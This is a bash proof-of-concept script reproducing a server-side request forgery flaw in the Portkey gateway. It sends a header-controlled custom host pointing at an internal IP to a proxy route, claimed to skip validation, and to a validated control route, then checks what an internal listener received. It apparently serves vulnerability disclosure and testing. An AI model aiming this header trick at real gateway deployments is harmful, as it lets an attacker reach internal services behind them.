#!/usr/bin/env bash
# PTK-SSRF-01 reproduction.
#
# Requirements:
#   - Portkey gateway (1.15.2, commit 669825c) running on 127.0.0.1:8787
#     start with: npx tsx src/start-server.ts --port=8787 --headless
#   - python3
#
# The listener must bind an address that is private from the gateway's point of view but
# NOT loopback: 127.0.0.1 is in the default TRUSTED_CUSTOM_HOSTS list, so it would be
# accepted on the validated route too and the differential would prove nothing.
# Default: the docker0 bridge address on this host.
set -u
GATEWAY="${GATEWAY:-http://127.0.0.1:8787}"
INTERNAL_IP="${INTERNAL_IP:-172.17.0.1}"
PORT="${PORT:-9009}"
HIT="/tmp/ptk-ssrf-hit.json"
HERE="$(cd "$(dirname "$0")" && pwd)"

python3 "$HERE/internal_listener.py" "$INTERNAL_IP" "$PORT" "$HIT" &
LISTENER_PID=$!
trap 'kill "$LISTENER_PID" 2>/dev/null' EXIT
sleep 1

payload='{"model":"gpt-4o","messages":[{"role":"user","content":"PTK-SSRF-01"}]}'

echo "=== 1. vulnerable route: POST /v1/proxy/openai/chat/completions"
rm -f "$HIT"
curl -s -m 20 -w '\nHTTP=%{http_code}\n' -X POST \
  "$GATEWAY/v1/proxy/openai/chat/completions" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: http://$INTERNAL_IP:$PORT" \
  -d "$payload"
echo "--- what the internal listener received:"
cat "$HIT" 2>/dev/null || echo "(nothing)"
echo

echo "=== 2. control: POST /v1/chat/completions (validator applied)"
rm -f "$HIT"
curl -s -m 20 -w '\nHTTP=%{http_code}\n' -X POST \
  "$GATEWAY/v1/chat/completions" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: http://$INTERNAL_IP:$PORT" \
  -d "$payload"
echo "--- what the internal listener received:"
cat "$HIT" 2>/dev/null || echo "(nothing)"
